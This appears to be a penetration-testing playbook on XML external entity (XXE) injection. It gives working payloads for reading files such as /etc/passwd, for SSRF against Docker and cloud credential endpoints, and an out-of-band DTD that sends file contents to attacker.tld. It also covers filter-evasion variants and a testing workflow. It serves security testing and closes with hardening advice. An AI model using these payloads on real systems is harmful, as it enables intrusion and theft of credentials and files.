---
name: xxe
description: XXE testing — external entity injection, file disclosure, and SSRF reached through XML parsers
---

# XXE

External entity processing is a parser-level problem. What it gives you depends on the stack: local file reads, SSRF into internal control planes, denial of service through entity expansion, and sometimes code execution through XInclude/XSLT or language-specific wrappers. Until you have confirmed the parser is hardened, treat all XML as hostile.

## Where It Applies

**Capabilities**
- File disclosure: read server files and configuration
- SSRF: reach metadata services, internal admin panels, and service ports
- DoS: entity expansion (billion laughs) and amplification of external resources

**Entry points**
- REST/SOAP/SAML/XML-RPC, file uploads (SVG, Office)
- PDF generators, build and report pipelines, config importers

**Transclusion**
- XInclude and XSLT `document()` pulling in external resources

## High-Value Targets

**File uploads**
- SVG/MathML, Office files (docx/xlsx/ods/odt), and XML archives
- Android/iOS plists and project config imports

**Protocols**
- SOAP, XML-RPC, WebDAV, and SAML (ACS endpoints)
- RSS/Atom feeds, server-side renderers, and converters

**Less obvious paths**
- Parameters called "xml", "upload", "import", "transform", "xslt", "xsl", "xinclude"
- Headers that carry processing instructions

## Detection Channels

### Direct

- Entity content surfaces in the HTTP response, the transformed output, or an error page

### Error-Based

- Trigger parser errors that interpolate path fragments or file content into the message

### OAST

- Blind XXE through parameter entities and external DTDs; verify with DNS/HTTP callbacks
- Leak small secrets (hostnames, tokens) through request paths or parameters
- Get the callback host from `interactsh-client -v` and use it as the
  external DTD host (e.g. `<!ENTITY % ex SYSTEM "http://xyz.oast.fun/x.dtd">`).
  The DNS/HTTP hit shows up on interactsh stdout.

### Timing

- Request a slow or unroutable resource and compare latency (connect vs read timeouts)

## Core Payloads

### Local File

```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<r>&xxe;</r>
```

```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>
<r>&xxe;</r>
```

### SSRF

```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "http://127.0.0.1:2375/version">]>
<r>&xxe;</r>
```

```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI">]>
<r>&xxe;</r>
```

### OOB Parameter Entity

```xml
<!DOCTYPE x [<!ENTITY % dtd SYSTEM "http://attacker.tld/evil.dtd"> %dtd;]>
```

evil.dtd:
```xml
<!ENTITY % f SYSTEM "file:///etc/hostname">
<!ENTITY % e "<!ENTITY &#x25; exfil SYSTEM 'http://%f;.attacker.tld/'>">
%e; %exfil;
```

## Core Flaws

### Parameter Entities

- Define parameter entities in the DTD subset, then use them to construct secondary entities that carry data out
- This works even after sanitization has removed general entities from the tree

### XInclude

```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</root>
```

Try it when entity resolution is blocked but the pipeline still enables XInclude.

### XSLT Document

An XSLT processor will fetch external resources through `document()`:

```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:copy-of select="document('file:///etc/passwd')"/>
  </xsl:template>
</xsl:stylesheet>
```

Look for transform endpoints, reporting engines (XSLT/Jasper/FOP), and consumers of the xml-stylesheet PI.

### Protocol Wrappers

- Java: `jar:`, `netdoc:`
- PHP: `php://filter`, `expect://` (when the module is enabled)
- Gopher: hand-built requests to Redis/FCGI where the client allows non-HTTP schemes

## Workarounds

**Encoding variants**
- Declarations in UTF-16 or UTF-7, with mixed newlines
- CDATA sections and comments that defeat naive filters

**DOCTYPE variants**
- PUBLIC vs SYSTEM, and mixed-case `<!DoCtYpE>`
- Internal and external subsets, plus how multiple DOCTYPEs are handled

**Network controls**
- Network blocked but the filesystem readable: switch to local file disclosure
- Files blocked but the network open: switch to SSRF/OAST

## Special Contexts

### SOAP

```xml
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <!DOCTYPE d [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
    <d>&xxe;</d>
  </soap:Body>
</soap:Envelope>
```

### SAML

- The assertion is signed XML, but parsers that run before signature verification may still expand entities or process XInclude
- Probe ACS endpoints with the smallest possible payload

### SVG and Renderers

- Both inline SVG and server-side SVG-to-PNG/PDF renderers parse XML
- Try local file reads through entities or XInclude

### Office Docs

- OOXML files (docx/xlsx/pptx) are ZIP archives of XML
- Inject into document.xml, rels, or drawing XML, then repackage

## Workflow

1. **Inventory consumers**: every endpoint, upload parser, background job, CLI tool, converter, and third-party SDK that touches XML
2. **Probe capability**: DOCTYPE acceptance, external entity resolution, network access, XInclude/XSLT support
3. **Build an oracle**: error shape, length/ETag diffs, OAST callbacks
4. **Escalate**: file or SSRF payloads aimed at the target
5. **Check parity**: confirm the same options apply across REST, SOAP, SAML, uploads, and background jobs

## Proving It

1. Show a minimal payload that establishes the parser capability (DOCTYPE/XInclude/XSLT)
2. Prove controlled access to a file path or internal URL with reproducible evidence
3. For blind channels, use OAST and link the callback to the request that caused it
4. Show that behaviour is consistent across channels (an upload path and a SOAP path, for example)
5. State the blast radius precisely: which files or data were reached, which internal targets were proven

## Not a Finding

- The parser accepts DOCTYPE but never resolves entities, and no transclusion path exists
- A filter or sandbox returns the entity string verbatim, with no IO performed
- Mocks and stubs report success without touching the network or filesystem
- XML is parsed only by the client, with nothing server-side

## Consequences

- Credentials, keys, configuration, source code, and environment secrets leak
- Cloud metadata and token services, plus internal admin panels, become reachable
- Entity expansion or slow external resources produce denial of service
- XSLT or `expect://` gives code execution on an insecure stack

## Field Notes

1. Start with OAST; it makes the least noise on production-like paths
2. If content is sanitized, use error-based and length/ETag diffs
3. Test XInclude/XSLT, which often remain enabled after entity resolution is disabled
4. Aim SSRF at known internal ports (kubelet, Docker, Redis, metadata) before trying public hosts
5. For uploads, repackage OOXML/SVG instead of sending standalone XML; many apps parse them implicitly
6. Keep payloads small; leave billion-laughs for when DoS is the actual question
7. Exercise background processors separately; they often run different parser settings
8. Read parser options in code and config; a WAF is not a reliable DOCTYPE block
9. Combine with path traversal and deserialization wherever XML feeds a downstream system
10. Document the parser behaviour per stack; defenses must match the real libraries and flags

## Closing

Harden the parsers: forbid DOCTYPE, disable external entity resolution, and cut network access for every XML processor and transformer on every code path.
